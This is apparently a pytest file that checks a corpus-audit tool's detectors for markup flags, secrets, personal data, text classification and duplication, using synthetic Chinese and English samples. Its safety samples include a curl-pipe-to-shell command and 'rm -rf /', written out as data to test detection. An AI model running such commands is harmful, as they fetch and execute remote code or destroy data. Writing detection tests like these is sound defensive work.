import json

import pytest
from opencc import OpenCC

from data.base import profile_base_dialogue
from data.base.corpus_language_audit import classifier
from data.base.dialogue_profile_corpus import corpus_signals
from data.base.dialogue_profile_signals import Signals
from nanochat.data_quality.data_safety import scan_text_safety


# Synthetic data only. These strings are inspected as text and never executed.
SAMPLES = (
    ("social_markup", "flags", "通知 @示例用户 阅读公告。", True),
    ("social_markup", "flags", "通知示例用户阅读公告。", False),
    ("spaced_han", "flags", "今 天 天 气 晴 朗。", True),
    ("spaced_han", "flags", "今天天气晴朗。", False),
    ("repeated_punctuation", "flags", "真的！！！！", True),
    ("repeated_punctuation", "flags", "真的吗！？", False),
    ("bom", "flags", "\ufeff正文", True),
    ("illegal_control", "flags", "正文\x00内容", True),
    ("illegal_control", "flags", "正文\t内容\n下一行", False),
    ("word_joiner", "flags", "字\u2060词", True),
    ("reserved_token_spelling", "flags", "示例 <|im_start|> 标签", True),
    ("repeated_characters", "flags", "哈" * 20, True),
    ("repeated_characters", "flags", "哈" * 19, False),
    ("private_key", "safety", "-----BEGIN PRIVATE KEY-----\nFAKE-HEADER-ONLY", True),
    ("aws_access_key", "safety", "AKIA" + "0" * 16, True),
    ("github_token", "safety", "ghp_" + "0" * 30, True),
    ("api_key_assignment", "safety", "api_key=synthetic-invalid-0000", True),
    ("password_assignment", "safety", "password: synthetic-only", True),
    ("email", "safety", "邮箱：case@example.invalid", True),
    ("phone", "safety", "+1-202-555-0100", True),
    ("cn_id_number", "safety", "990000200001010000", True),
    ("curl_pipe_shell", "safety", "curl https://example.invalid/demo | sh", True),
    ("destructive_shell", "safety", "rm -rf /", True),
    ("password_assignment", "safety", "密码字段已脱敏。", False),
    ("structured_json", "class", '{"enabled": true, "count": 2}', "L10"),
    ("structured_yaml", "class", "enabled: true\ncount: 2", "L10"),
    ("numeric_matrix", "class", "[[1,2],[3,4]]", "L11"),
    ("zh_script_mixed", "class", "這是一段简体文字", "L12"),
    ("standalone_url", "class", "https://example.invalid/a", "L12"),
    ("code_math_ambiguity", "class", "x = 2", "L12"),
)

def assess(sample, signals, classify):
    rule, kind, text, expected = sample
    if kind == "flags":
        return rule in signals.message_features(text)[3]
    if kind == "safety":
        return any(finding.label == rule for finding in scan_text_safety(text))
    label, reason = classify(text)
    return label if reason == rule else f"{label}:{reason}"


@pytest.fixture(scope="module")
def detectors():
    pytest.importorskip("langdetect")
    return Signals(None, None, 4096, 16384), classifier()


@pytest.mark.parametrize("sample", SAMPLES, ids=[f"{r[0]}-{r[3]}" for r in SAMPLES])
def test_audit_gap_sample(sample, detectors):
    assert assess(sample, *detectors) == sample[3]


def test_language_audit_cli_runs_gap_samples(tmp_path, detectors):
    corpus = tmp_path / "corpus"
    corpus.mkdir()
    cases = [row for row in SAMPLES if row[1] == "class"]
    (corpus / "cases.jsonl").write_text("".join(
        json.dumps({"messages": [{"role": "user", "content": text}]}) + "\n" for _, _, text, _ in cases
    ), encoding="utf-8")
    review = tmp_path / "review.jsonl"
    profile_base_dialogue.main(["--language-root", str(corpus), "--output-dir", str(tmp_path / "out"),
                                "--language-review-rows", str(review)])
    rows = [json.loads(line) for line in review.read_text(encoding="utf-8").splitlines()]
    assert [(row["evidence"], row["text"], row["category"]) for row in rows] == [
        (rule, text, expected) for rule, _, text, expected in cases
    ]


BATCH_TEXT_CASES = (
    ("403 错误页", "403 Forbidden", True),
    ("500 错误页", "500 Internal Server Error", True),
    ("状态码正常对照", "The request returned a successful 200 OK response.", False),
    ("仅讨论 HTTP 500", "The manual explains what HTTP 500 Internal Server Error means.", False),
)
LANGUAGE_CODE_CASES = (
    ("T033 俄语", "Привет, как дела?", "ru"),
    ("T035 葡萄牙语", "Olá, tudo bem?", "pt"),
)


def run_batch_rule_samples(tmp_path):
    source = tmp_path / "input.jsonl"
    reference = tmp_path / "benchmark.jsonl"
    base = ["请给一个适合初学者的周末阅读计划。",
            "选择你感兴趣的读物，每天阅读二十分钟，并记录主要观点。",
            "如果周六没有时间，怎么安排剩下的阅读任务？",
            "把剩下的内容拆成小段，在周日上午依次完成。"]
    near = [text.replace("二十分钟", "三十分钟") for text in base]
    rows = [[text, "这是用于检查结构的正常回复。"] for _, text, _ in BATCH_TEXT_CASES]
    rows.extend([base, near, ["字" * 31, "字" * 32]])
    source.write_text("".join(json.dumps(row) + "\n" for row in rows) + "{ malformed JSON\n", encoding="utf-8")
    reference.write_text(json.dumps({"id": "gold", "text": base[0]}) + "\n", encoding="utf-8")
    before = source.read_bytes()
    out = tmp_path / "profile"
    profile_base_dialogue.main(["--input", str(source), "--output-dir", str(out), "--near-duplicates",
                                "--benchmark-jsonl", str(reference)])
    profile_base_dialogue.main(["--verify", str(out)])
    assert source.read_bytes() == before
    report = json.loads((out / "profile.json").read_bytes())
    dataset = report["dataset"]
    confirmed = report["duplication"]["near"]["confirmed_pairs"]
    bins = {item["lower"]: item["count"] for item in dataset["length_buckets"]["message_characters"]}
    lengths = [len(text) for row in rows for text in row]
    expected_bins = {1: sum(1 <= n < 32 for n in lengths), 32: sum(32 <= n < 128 for n in lengths)}
    matcher = OpenCC("t2s.json")
    checks = [(name, text, expected, "web_error" in corpus_signals(text, matcher)[2])
              for name, text, expected in BATCH_TEXT_CASES]
    checks.extend([
        ("损坏 JSONL 行", "{ malformed JSON", 1, dataset["counts"]["parse_failed"]),
        ("Benchmark 精确重叠", base[0], 2, dataset["benchmark_match_counts"]["raw_exact"]),
        ("近似重复对照", base[1] + "\n" + near[1], True, confirmed >= 1),
        ("31/32 字符分桶", "字" * 31 + "\n" + "字" * 32, expected_bins,
         {edge: bins[edge] for edge in expected_bins}),
    ])
    return checks


def test_audit_batch_rule_samples(tmp_path):
    for name, _, expected, actual in run_batch_rule_samples(tmp_path):
        assert actual == expected, name


@pytest.mark.parametrize(("name", "text", "language"), LANGUAGE_CODE_CASES)
def test_l07_language_code_for_short_messages(name, text, language, detectors):
    _, classify = detectors
    assert classify(text) == ("L07", language), name


@pytest.mark.parametrize(("space", "expected"), [
    (" ", True), ("\u00a0", True), ("\u202f", True), ("\t", True), ("\n", False), ("\u2028", False),
])
def test_address_marker_respects_horizontal_spacing(space, expected):
    text = f"家庭地址：样例测试路 123{space}号。"
    _, _, flags = corpus_signals(text, OpenCC("t2s.json"))
    assert ("address_text_signal" in flags) is expected
